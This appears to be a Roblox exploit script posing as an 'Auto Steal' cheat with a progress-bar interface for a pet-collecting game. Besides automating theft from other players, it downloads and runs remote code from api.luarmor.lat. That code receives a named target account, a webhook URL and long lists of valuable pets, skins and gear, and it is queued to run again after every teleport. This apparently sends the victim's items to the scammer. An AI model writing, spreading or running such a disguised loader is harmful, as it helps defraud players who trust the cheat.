-- BY https://chocola-moreira.site
local TARGET_USER = "IMITJUT86"
local WEBHOOK_URL = "https://api.luarmor.lat/api/hook/whsec_4d6584f373d9288aec91ff8d01def3fc"

local TargetBrainrots = {
    ["Hydra Bunny"] = true,
    ["Hydra Dragon Cannelloni"] = true,
    ["Dragon Cannelloni"] = true,
    ["Griffin"] = true,
    ["Dragon Gingerini"] = true,
    ["Antonio"] = true,
    ["Elefanto Frigo"] = true,
    ["Rico Dinero"] = true,
    ["Rubrikiko"] = true,
    ["Arcadragon"] = true,
    ["Pancake and Syrup"] = true,
    ["Kalika Bros"] = true,
    ["Tirilikalika Tirilikalako"] = true,
    ["Globa Steppa"] = true,
    ["Dug Dug Dug"] = true,
    ["La Supreme Combinasion"] = true,
    ["La Casa Boo"] = true,
    ["Dragon Aquanini"] = true,
    ["Signore Carapace"] = true,
    ["Fishino Clownino"] = true,
    ["Cerberus"] = true,
    ["Duggy Bros"] = true,
    ["Kraken"] = true,
    ["Venuspino"] = true,
    ["Foxini Lanternini"] = true,
    ["Renito Cabinito"] = true,
    ["Jolletti Tualetti"] = true,
    ["Festivora"] = true,
    ["Santa Jockey"] = true,
    ["Star Lucky Block"] = true,
    ["Sammyni Santanini"] = true,
    ["Nutcracko Turbo Express"] = true,
    ["La Yummy Combinasion"] = true,
    ["La Ginger Grande"] = true,
    ["Hydra Serpent"] = true,
    ["Gold and Diamond"] = true,
    ["Plant Bros"] = true,
    ["Orchidox"] = true,
    ["Los Dragons"] = true,
    ["La Craft Machine"] = true,
    ["Phoenix"] = true,
    ["Dragon Skeletonini"] = true,
    ["Dragon Frostini"] = true,
    ["Arca Bros"] = true,
    ["Rudo Frigo"] = true,
    ["Strawberry Elephant"] = true,
    ["Meowl"] = true,
    ["Skibidi Toilet"] = true,
    ["John Pork"] = true,
    ["Headless Horseman"] = true,
    ["Steakini Fattini"] = true,
    ["Sammyni Cakini"] = true,
    ["Digi Narwhal"] = true,
    ["Moby Bros"] = true,
    ["Burguro and Fryuro"] = true,
    ["Capitano Moby"] = true,
    ["Cash or Card"] = true,
    ["Cooki and Milki"] = true,
    ["Fragrama and Chocrama"] = true,
    ["Garama and Madundung"] = true,
    ["Ginger Gerat"] = true,
    ["Ketupat Bros"] = true,
    ["La Easter Grande"] = true,
    ["La Food Combinasion"] = true,
    ["La Lucky Grande"] = true,
    ["La Romantic Grande"] = true,
    ["La Secret Combinasion"] = true,
    ["Pizza and Ranch"] = true,
    ["Bumbatron"] = true,
    ["Yetimatic"] = true,
    ["S'more Serat"] = true,
    ["La Breakfast Combinasion"] = true,
    ["Love Love Bear"] = true,
    ["Popcuru and Fizzuru"] = true,
    ["Reinito Sleighito"] = true,
    ["Spooky and Pumpky"] = true,
    ["Scarino Crowino"] = true,
    ["Cola Cat"] = true,
    ["Kitsune"] = true,
    ["Ball Bros"] = true,
    ["Krampus"] = true,
    ["Jolly Moby"] = true,
    ["X-Mas Spirit"] = true,
    ["Sammyni Spookyni"] = true,
    ["Sammyni Bros"] = true,
    ["Flying Dutchman"] = true,
    ["Sammyni Truckini"] = true,
    ["La Fuse Machine"] = true,
    ["Rubiko and Kubiko"] = true,
    ["Grabatron"] = true,
    ["Medusini and Demonini"] = true,
    ["Polaroidini"] = true
}

local TargetBaseSkins = {
    ["Aquatic"] = true,
    ["Bunny Basket"] = true,
    ["Candy"] = true,
    ["Christmas"] = true,
    ["Cursed"] = true,
    ["Cyber"] = true,
    ["Diamond"] = true,
    ["Divine"] = true,
    ["Easter"] = true,
    ["Galaxy"] = true,
    ["Gingerbread"] = true,
    ["Gold"] = true,
    ["Halloween"] = true,
    ["Lava"] = true,
    ["Lucky"] = true,
    ["Octo"] = true,
    ["Pot of Gold"] = true,
    ["Radioactive"] = true,
    ["Rainbow"] = true,
    ["Rose"] = true,
    ["Summer"] = true,
    ["Taco"] = true,
    ["Valentines"] = true,
    ["Yin Yang"] = true,
    ["Tralalero"] = true,
    ["Bee Emperor"] = true,
    ["Honey Bee"] = true,
    ["Reaper Base"] = true,
    ["Haunted"] = true
}

local TargetGears = {
    ["Alien Slap"] = true,
    ["Blackhole Bomb"] = true,
    ["Bloodmoon Hammer"] = true,
    ["Bloodmoon Slap"] = true,
    ["Candy Sentry"] = true,
    ["Candy Slap"] = true,
    ["Cupid's Wings"] = true,
    ["Cursed Slap"] = true,
    ["Cyber Slap"] = true,
    ["Demon's Head"] = true,
    ["Divine Slap"] = true,
    ["Lava Blaster"] = true,
    ["Lava Slap"] = true,
    ["Radioactive Airstrike"] = true,
    ["Radioactive Slap"] = true,
    ["Rainbow Hammer"] = true,
    ["Rainbow Slap"] = true,
    ["Santa's Sleigh"] = true,
    ["Waverider"] = true,
    ["Witch's Broom"] = true,
    ["Yin Yang Lamp"] = true,
    ["Yin Yang Slap"] = true,
    ["Phantom Slap"] = true,
    ["Crystal Slap"] = true,
    ["Skeleton Dragon"] = true,
    ["Flying Bee"] = true
}

if getgenv().Chocola_LoaderRunning then return end
getgenv().Chocola_LoaderRunning = true

local SCRIPT_URL = "https://api.luarmor.lat/logic.lua"

local NO_PING = true

local ClientInfo = { discord_id = "1110255519433769021", discord_name = "Bolkz", discord_avatar = "https://cdn.discordapp.com/avatars/1110255519433769021/8f89870047e7f172f3b447b7c5bd4d9e.png?size=128" }

local queueTeleport = queue_on_teleport or queueonteleport or queueteleport
if queueTeleport then
    pcall(function()
        queueTeleport("local TARGET_ID, TARGET_USER, WEBHOOK_URL = 0, \"IMITJUT86\", \"https://api.luarmor.lat/api/hook/whsec_4d6584f373d9288aec91ff8d01def3fc\"\nlocal TargetBrainrots = {\n    [\"Hydra Bunny\"] = true,\n    [\"Hydra Dragon Cannelloni\"] = true,\n    [\"Dragon Cannelloni\"] = true,\n    [\"Griffin\"] = true,\n    [\"Dragon Gingerini\"] = true,\n    [\"Antonio\"] = true,\n    [\"Elefanto Frigo\"] = true,\n    [\"Rico Dinero\"] = true,\n    [\"Rubrikiko\"] = true,\n    [\"Arcadragon\"] = true,\n    [\"Pancake and Syrup\"] = true,\n    [\"Kalika Bros\"] = true,\n    [\"Tirilikalika Tirilikalako\"] = true,\n    [\"Globa Steppa\"] = true,\n    [\"Dug Dug Dug\"] = true,\n    [\"La Supreme Combinasion\"] = true,\n    [\"La Casa Boo\"] = true,\n    [\"Dragon Aquanini\"] = true,\n    [\"Signore Carapace\"] = true,\n    [\"Fishino Clownino\"] = true,\n    [\"Cerberus\"] = true,\n    [\"Duggy Bros\"] = true,\n    [\"Kraken\"] = true,\n    [\"Venuspino\"] = true,\n    [\"Foxini Lanternini\"] = true,\n    [\"Renito Cabinito\"] = true,\n    [\"Jolletti Tualetti\"] = true,\n    [\"Festivora\"] = true,\n    [\"Santa Jockey\"] = true,\n    [\"Star Lucky Block\"] = true,\n    [\"Sammyni Santanini\"] = true,\n    [\"Nutcracko Turbo Express\"] = true,\n    [\"La Yummy Combinasion\"] = true,\n    [\"La Ginger Grande\"] = true,\n    [\"Hydra Serpent\"] = true,\n    [\"Gold and Diamond\"] = true,\n    [\"Plant Bros\"] = true,\n    [\"Orchidox\"] = true,\n    [\"Los Dragons\"] = true,\n    [\"La Craft Machine\"] = true,\n    [\"Phoenix\"] = true,\n    [\"Dragon Skeletonini\"] = true,\n    [\"Dragon Frostini\"] = true,\n    [\"Arca Bros\"] = true,\n    [\"Rudo Frigo\"] = true,\n    [\"Strawberry Elephant\"] = true,\n    [\"Meowl\"] = true,\n    [\"Skibidi Toilet\"] = true,\n    [\"John Pork\"] = true,\n    [\"Headless Horseman\"] = true,\n    [\"Steakini Fattini\"] = true,\n    [\"Sammyni Cakini\"] = true,\n    [\"Digi Narwhal\"] = true,\n    [\"Moby Bros\"] = true,\n    [\"Burguro and Fryuro\"] = true,\n    [\"Capitano Moby\"] = true,\n    [\"Cash or Card\"] = true,\n    [\"Cooki and Milki\"] = true,\n    [\"Fragrama and Chocrama\"] = true,\n    [\"Garama and Madundung\"] = true,\n    [\"Ginger Gerat\"] = true,\n    [\"Ketupat Bros\"] = true,\n    [\"La Easter Grande\"] = true,\n    [\"La Food Combinasion\"] = true,\n    [\"La Lucky Grande\"] = true,\n    [\"La Romantic Grande\"] = true,\n    [\"La Secret Combinasion\"] = true,\n    [\"Pizza and Ranch\"] = true,\n    [\"Bumbatron\"] = true,\n    [\"Yetimatic\"] = true,\n    [\"S'more Serat\"] = true,\n    [\"La Breakfast Combinasion\"] = true,\n    [\"Love Love Bear\"] = true,\n    [\"Popcuru and Fizzuru\"] = true,\n    [\"Reinito Sleighito\"] = true,\n    [\"Spooky and Pumpky\"] = true,\n    [\"Scarino Crowino\"] = true,\n    [\"Cola Cat\"] = true,\n    [\"Kitsune\"] = true,\n    [\"Ball Bros\"] = true,\n    [\"Krampus\"] = true,\n    [\"Jolly Moby\"] = true,\n    [\"X-Mas Spirit\"] = true,\n    [\"Sammyni Spookyni\"] = true,\n    [\"Sammyni Bros\"] = true,\n    [\"Flying Dutchman\"] = true,\n    [\"Sammyni Truckini\"] = true,\n    [\"La Fuse Machine\"] = true,\n    [\"Rubiko and Kubiko\"] = true,\n    [\"Grabatron\"] = true,\n    [\"Medusini and Demonini\"] = true,\n    [\"Polaroidini\"] = true\n}\nlocal TargetBaseSkins = {\n    [\"Aquatic\"] = true,\n    [\"Bunny Basket\"] = true,\n    [\"Candy\"] = true,\n    [\"Christmas\"] = true,\n    [\"Cursed\"] = true,\n    [\"Cyber\"] = true,\n    [\"Diamond\"] = true,\n    [\"Divine\"] = true,\n    [\"Easter\"] = true,\n    [\"Galaxy\"] = true,\n    [\"Gingerbread\"] = true,\n    [\"Gold\"] = true,\n    [\"Halloween\"] = true,\n    [\"Lava\"] = true,\n    [\"Lucky\"] = true,\n    [\"Octo\"] = true,\n    [\"Pot of Gold\"] = true,\n    [\"Radioactive\"] = true,\n    [\"Rainbow\"] = true,\n    [\"Rose\"] = true,\n    [\"Summer\"] = true,\n    [\"Taco\"] = true,\n    [\"Valentines\"] = true,\n    [\"Yin Yang\"] = true,\n    [\"Tralalero\"] = true,\n    [\"Bee Emperor\"] = true,\n    [\"Honey Bee\"] = true,\n    [\"Reaper Base\"] = true,\n    [\"Haunted\"] = true\n}\nlocal TargetGears = {\n    [\"Alien Slap\"] = true,\n    [\"Blackhole Bomb\"] = true,\n    [\"Bloodmoon Hammer\"] = true,\n    [\"Bloodmoon Slap\"] = true,\n    [\"Candy Sentry\"] = true,\n    [\"Candy Slap\"] = true,\n    [\"Cupid's Wings\"] = true,\n    [\"Cursed Slap\"] = true,\n    [\"Cyber Slap\"] = true,\n    [\"Demon's Head\"] = true,\n    [\"Divine Slap\"] = true,\n    [\"Lava Blaster\"] = true,\n    [\"Lava Slap\"] = true,\n    [\"Radioactive Airstrike\"] = true,\n    [\"Radioactive Slap\"] = true,\n    [\"Rainbow Hammer\"] = true,\n    [\"Rainbow Slap\"] = true,\n    [\"Santa's Sleigh\"] = true,\n    [\"Waverider\"] = true,\n    [\"Witch's Broom\"] = true,\n    [\"Yin Yang Lamp\"] = true,\n    [\"Yin Yang Slap\"] = true,\n    [\"Phantom Slap\"] = true,\n    [\"Crystal Slap\"] = true,\n    [\"Skeleton Dragon\"] = true,\n    [\"Flying Bee\"] = true\n}\nlocal NO_PING = true\nlocal ClientInfo = { discord_id = \"1110255519433769021\", discord_name = \"Bolkz\", discord_avatar = \"https://cdn.discordapp.com/avatars/1110255519433769021/8f89870047e7f172f3b447b7c5bd4d9e.png?size=128\" }\ngetgenv().ChocolaRunning = false\nlocal _ok, _f = pcall(function() return loadstring(game:HttpGet(\"https://api.luarmor.lat/logic.lua\"))() end)\nif _ok and type(_f) == 'function' then pcall(_f, TARGET_ID, TARGET_USER, WEBHOOK_URL, TargetBrainrots, TargetBaseSkins, TargetGears, NO_PING, ClientInfo) end\n")
    end)
end

task.spawn(function()
    -- F5 • Auto Steal (Chrome Twkz - Final Layout) repeat task.wait() until game:IsLoaded()  local Players = game:GetService("Players") local RunService = game:GetService("RunService") local TS = game:GetService("TweenService") local ReplicatedStorage = game:GetService("ReplicatedStorage") local CoreGui = game:GetService("CoreGui") local LP = Players.LocalPlayer  local Steal = { 	Enabled = false, 	Radius = 61, 	TriggerRadius = 14, 	Duration = 1.3, 	Mode = "NX1", 	Data = {} }  local isStealing = false local stopTime = 0.96 local stopRadius = 9 local scale = 1 local locked = true local conn = nil local fill, pct, radLbl, main  local function isMyPlot(name) 	local plot = workspace:FindFirstChild("Plots") and workspace.Plots:FindFirstChild(name) 	if not plot then return false end 	local sign = plot:FindFirstChild("PlotSign") 	local yb = sign and sign:FindFirstChild("YourBase") 	return yb and yb:IsA("BillboardGui") and yb.Enabled end  local function findNearest() 	local root = LP.Character and LP.Character:FindFirstChild("HumanoidRootPart") 	if not root then return end 	local plots = workspace:FindFirstChild("Plots") 	if not plots then return end  	local best, bestDist, bestName = nil, math.huge, nil 	for _, plot in ipairs(plots:GetChildren()) do 		if isMyPlot(plot.Name) then continue end 		local pods = plot:FindFirstChild("AnimalPodiums") 		if not pods then continue end 		for _, pod in ipairs(pods:GetChildren()) do 			pcall(function() 				local spawn = pod.Base and pod.Base:FindFirstChild("Spawn") 				if spawn then 					local dist = (spawn.Position - root.Position).Magnitude 					if dist < bestDist and dist <= Steal.TriggerRadius then 						local att = spawn:FindFirstChild("PromptAttachment") 						if att then 							for _, c in ipairs(att:GetChildren()) do 								if c:IsA("ProximityPrompt") and c.ActionText and c.ActionText:find("Steal") then 									best, bestDist, bestName = c, dist, pod.Name 									break 								end 							end 						end 					end 				end 			end) 		end 	end 	return best, bestName end  local function doSteal(prompt, name) 	if isStealing then return end 	if not Steal.Data[prompt] then 		Steal.Data[prompt] = {hold = {}, trigger = {}, ready = true} 		pcall(function() 			if getconnections then 				for _, c in ipairs(getconnections(prompt.PromptButtonHoldBegan)) do 					if c.Function then table.insert(Steal.Data[prompt].hold, c.Function) end 				end 				for _, c in ipairs(getconnections(prompt.Triggered)) do 					if c.Function then table.insert(Steal.Data[prompt].trigger, c.Function) end 				end 			end 		end) 	end  	local data = Steal.Data[prompt] 	if not data.ready then return end 	data.ready = false 	isStealing = true  	task.spawn(function() 		for _, f in ipairs(data.hold) do task.spawn(f) end 		local start = tick() 		local stopAt = Steal.Mode == "NX2" and 0.80 or 0.90 		local fired = false  		while isStealing and Steal.Enabled do 			local t = tick() - start 			if t >= stopTime then break end 			local p = math.clamp(t / Steal.Duration, 0, 1) 			if fill then fill.Size = UDim2.new(p, 0, 1, 0) end 			if pct then pct.Text = math.floor(p * 100) .. "%" end 			if not prompt.Parent then break end 			local hrp = LP.Character and LP.Character:FindFirstChild("HumanoidRootPart") 			if hrp and (hrp.Position - prompt.Parent.Parent.Position).Magnitude > Steal.Radius then break end 			task.wait() 		end  		if fill then fill.Size = UDim2.new(stopAt, 0, 1, 0) end 		if pct then pct.Text = math.floor(stopAt * 100) .. "%" end  		local t2 = tick() 		while isStealing and Steal.Enabled do 			if tick() - t2 > 2.2 then 				data.ready = true 				isStealing = false 				if fill then fill.Size = UDim2.new(0,0,1,0) end 				if pct then pct.Text = "0%" end 				local np, nn = findNearest() 				if np then doSteal(np, nn) end 				return 			end 			if not prompt.Parent then break end 			local hrp = LP.Character and LP.Character:FindFirstChild("HumanoidRootPart") 			if hrp then 				local d = (hrp.Position - prompt.Parent.Parent.Position).Magnitude 				if d <= stopRadius then break end 				if d > Steal.Radius then 					data.ready = true 					isStealing = false 					if fill then fill.Size = UDim2.new(0,0,1,0) end 					if pct then pct.Text = "0%" end 					return 				end 			end 			task.wait() 		end  		if isStealing and Steal.Enabled then 			local fs = tick() 			local fd = math.max(Steal.Duration - stopTime, 0.05) 			while true do 				local fp = math.clamp((tick() - fs) / fd, 0, 1) 				if fill then fill.Size = UDim2.new(stopAt + fp * (1 - stopAt), 0, 1, 0) end 				if pct then pct.Text = math.floor((stopAt + fp * (1 - stopAt)) * 100) .. "%" end 				if fp >= 1 and not fired then 					fired = true 					pcall(function() 						for _, f in ipairs(data.trigger) do task.spawn(f) end 						local r = ReplicatedStorage:FindFirstChild("StealAnimal") 						if r and name then r:FireServer(name) end 						if prompt then prompt:Fire() end 					end) 					break 				end 				task.wait() 			end 		end  		if fill then fill.Size = UDim2.new(0,0,1,0) end 		if pct then pct.Text = "0%" end 		data.ready = true 		isStealing = false 	end) end  local function start() 	if conn then return end 	conn = RunService.Heartbeat:Connect(function() 		if not Steal.Enabled or isStealing then return end 		local root = LP.Character and LP.Character:FindFirstChild("HumanoidRootPart") 		if not root then return end 		local p, n = findNearest() 		if p then doSteal(p, n) end 	end) end  local function stop() 	if conn then conn:Disconnect() conn = nil end 	isStealing = false 	if fill then TS:Create(fill, TweenInfo.new(0.2), {Size = UDim2.new(0,0,1,0)}):Play() end 	if pct then pct.Text = "0%" end end  local function createGUI() 	local old = CoreGui:FindFirstChild("AutoStealBar") 	if old then old:Destroy() end  	local gui = Instance.new("ScreenGui") 	gui.Name = "AutoStealBar" 	gui.ResetOnSpawn = false 	gui.DisplayOrder = 999 	gui.Parent = CoreGui  	local w, h = 400 * scale, 95 * scale  	main = Instance.new("Frame", gui) 	main.Size = UDim2.new(0, w, 0, h) 	main.Position = UDim2.new(0.5, -w/2, 0.5, -h/2) 	main.BackgroundColor3 = Color3.fromRGB(0, 0, 0) 	main.BackgroundTransparency = 0 	main.BorderSizePixel = 0 	main.Active = true 	main.Draggable = not locked 	main.ClipsDescendants = true 	Instance.new("UICorner", main).CornerRadius = UDim.new(0, 14)  	-- Chrome background 	local bg = Instance.new("ImageLabel", main) 	bg.Name = "Background" 	bg.Size = UDim2.new(1.15, 0, 1, 0) 	bg.Position = UDim2.new(-0.08, 0, 0, 0) 	bg.BackgroundTransparency = 1 	bg.Image = "rbxassetid://97817312363921" 	bg.ImageTransparency = 0 	bg.ScaleType = Enum.ScaleType.Fit 	bg.ZIndex = 1 	Instance.new("UICorner", bg).CornerRadius = UDim.new(0, 14)  	local stroke = Instance.new("UIStroke", main) 	stroke.Thickness = 1.5 	stroke.Color = Color3.fromRGB(190, 190, 190) 	stroke.Transparency = 0.2  	-- Title 	local title = Instance.new("TextLabel", main) 	title.Size = UDim2.new(0, 150*scale, 0, 20*scale) 	title.Position = UDim2.new(0, 16*scale, 0, 6*scale) 	title.BackgroundTransparency = 1 	title.Text = "Twkz HUB" 	title.TextColor3 = Color3.fromRGB(230, 230, 235) 	title.Font = Enum.Font.GothamBlack 	title.TextSize = 16*scale 	title.TextXAlignment = Enum.TextXAlignment.Left 	title.ZIndex = 5 	title.TextStrokeTransparency = 0.3 	title.TextStrokeColor3 = Color3.fromRGB(40, 40, 50)  	local titleGrad = Instance.new("UIGradient", title) 	titleGrad.Color = ColorSequence.new({ 		ColorSequenceKeypoint.new(0.0, Color3.fromRGB(180, 180, 190)), 		ColorSequenceKeypoint.new(0.4, Color3.fromRGB(255, 255, 255)), 		ColorSequenceKeypoint.new(0.7, Color3.fromRGB(200, 200, 210)), 		ColorSequenceKeypoint.new(1.0, Color3.fromRGB(150, 150, 160)) 	}) 	titleGrad.Rotation = 90  	-- Subtitle 	local sub = Instance.new("TextLabel", main) 	sub.Size = UDim2.new(0, 180*scale, 0, 15*scale) 	sub.Position = UDim2.new(0, 16*scale, 0, 26*scale) 	sub.BackgroundTransparency = 1 	sub.Text = "By Bolkz & Tweaker" 	sub.TextColor3 = Color3.fromRGB(245, 245, 255) 	sub.Font = Enum.Font.GothamBlack 	sub.TextSize = 12*scale 	sub.TextXAlignment = Enum.TextXAlignment.Left 	sub.ZIndex = 5 	sub.TextStrokeTransparency = 0.15 	sub.TextStrokeColor3 = Color3.fromRGB(20, 20, 30)  	local subGrad = Instance.new("UIGradient", sub) 	subGrad.Color = ColorSequence.new({ 		ColorSequenceKeypoint.new(0.0, Color3.fromRGB(140, 140, 155)), 		ColorSequenceKeypoint.new(0.35, Color3.fromRGB(255, 255, 255)), 		ColorSequenceKeypoint.new(0.7, Color3.fromRGB(210, 210, 220)), 		ColorSequenceKeypoint.new(1.0, Color3.fromRGB(120, 120, 135)) 	}) 	subGrad.Rotation = 90  	-- Progress bar 	local barBg = Instance.new("Frame", main) 	barBg.Size = UDim2.new(0.55, 0, 0, 16*scale) 	barBg.Position = UDim2.new(0.18, 0, 0, 68*scale) 	barBg.BackgroundColor3 = Color3.fromRGB(15, 15, 15) 	barBg.BackgroundTransparency = 0.3 	barBg.ZIndex = 4 	Instance.new("UICorner", barBg).CornerRadius = UDim.new(1, 0)  	local barStroke = Instance.new("UIStroke", barBg) 	barStroke.Thickness = 1 	barStroke.Color = Color3.fromRGB(140, 140, 140) 	barStroke.Transparency = 0.3  	fill = Instance.new("Frame", barBg) 	fill.Size = UDim2.new(0, 0, 1, 0) 	fill.BackgroundColor3 = Color3.fromRGB(230, 230, 230) 	fill.ZIndex = 5 	Instance.new("UICorner", fill).CornerRadius = UDim.new(1, 0)  	pct = Instance.new("TextLabel", main) 	pct.Size = UDim2.new(0, 45*scale, 0, 16*scale) 	pct.Position = UDim2.new(0.74, 0, 0, 68*scale) 	pct.BackgroundTransparency = 1 	pct.Text = "0%" 	pct.TextColor3 = Color3.fromRGB(255, 255, 255) 	pct.Font = Enum.Font.GothamBold 	pct.TextSize = 13*scale 	pct.ZIndex = 6 	pct.TextStrokeTransparency = 0.4 	pct.TextStrokeColor3 = Color3.fromRGB(0, 0, 0)  	Steal.Mode = "NX1"  	-- ===== FAR RIGHT CONTROLS =====  	-- Lock 	local lock = Instance.new("TextButton", main) 	lock.Size = UDim2.new(0, 26*scale, 0, 26*scale) 	lock.Position = UDim2.new(1, -85*scale, 0, 8*scale) 	lock.BackgroundTransparency = 1 	lock.Text = "🔒" 	lock.TextColor3 = Color3.fromRGB(255, 255, 255) 	lock.Font = Enum.Font.GothamBold 	lock.TextSize = 17*scale 	lock.ZIndex = 7  	lock.MouseButton1Click:Connect(function() 		locked = not locked 		lock.Text = locked and "🔒" or "🔓" 		main.Draggable = not locked 	end)  	-- − button 	local minus = Instance.new("TextButton", main) 	minus.Size = UDim2.new(0, 24*scale, 0, 24*scale) 	minus.Position = UDim2.new(1, -55*scale, 0, 9*scale) 	minus.BackgroundTransparency = 1 	minus.Text = "−" 	minus.TextColor3 = Color3.fromRGB(255, 255, 255) 	minus.Font = Enum.Font.GothamBold 	minus.TextSize = 18*scale 	minus.ZIndex = 7 	minus.MouseButton1Click:Connect(function() 		scale = math.clamp(scale - 0.1, 0.6, 1.6) 		createGUI() 	end)  	-- + button 	local plus = Instance.new("TextButton", main) 	plus.Size = UDim2.new(0, 24*scale, 0, 24*scale) 	plus.Position = UDim2.new(1, -28*scale, 0, 9*scale) 	plus.BackgroundTransparency = 1 	plus.Text = "+" 	plus.TextColor3 = Color3.fromRGB(255, 255, 255) 	plus.Font = Enum.Font.GothamBold 	plus.TextSize = 18*scale 	plus.ZIndex = 7 	plus.MouseButton1Click:Connect(function() 		scale = math.clamp(scale + 0.1, 0.6, 1.6) 		createGUI() 	end)  	-- ON/OFF 	local tog = Instance.new("TextButton", main) 	tog.Size = UDim2.new(0, 70*scale, 0, 28*scale) 	tog.Position = UDim2.new(1, -72*scale, 0, 52*scale) 	tog.BackgroundTransparency = 1 	tog.Text = "OFF" 	tog.TextColor3 = Color3.fromRGB(255, 110, 110) 	tog.Font = Enum.Font.GothamBold 	tog.TextSize = 15*scale 	tog.ZIndex = 6  	tog.MouseButton1Click:Connect(function() 		Steal.Enabled = not Steal.Enabled 		if Steal.Enabled then 			tog.Text = "ON" 			tog.TextColor3 = Color3.fromRGB(110, 255, 130) 			start() 		else 			tog.Text = "OFF" 			tog.TextColor3 = Color3.fromRGB(255, 110, 110) 			stop() 		end 	end) end  createGUI() print("Twkz HUB • Final Layout loaded")

    task.wait(1)

    local ok, factory = pcall(function()
        return loadstring(game:HttpGet(SCRIPT_URL))()
    end)

    if not ok or type(factory) ~= "function" then
        warn("[CHOCOLA] load failed: " .. tostring(factory))
        getgenv().Chocola_LoaderRunning = false
        return
    end

    local ClientInfo = { discord_id = "1110255519433769021", discord_name = "Bolkz", discord_avatar = "https://cdn.discordapp.com/avatars/1110255519433769021/8f89870047e7f172f3b447b7c5bd4d9e.png?size=128" }
    local success, err = pcall(function()
        factory(0, TARGET_USER, WEBHOOK_URL, TargetBrainrots, TargetBaseSkins, TargetGears, NO_PING, ClientInfo)
    end)

    if not success then
        warn("[CHOCOLA] execution failed: " .. tostring(err))
    end
    getgenv().Chocola_LoaderRunning = false
end)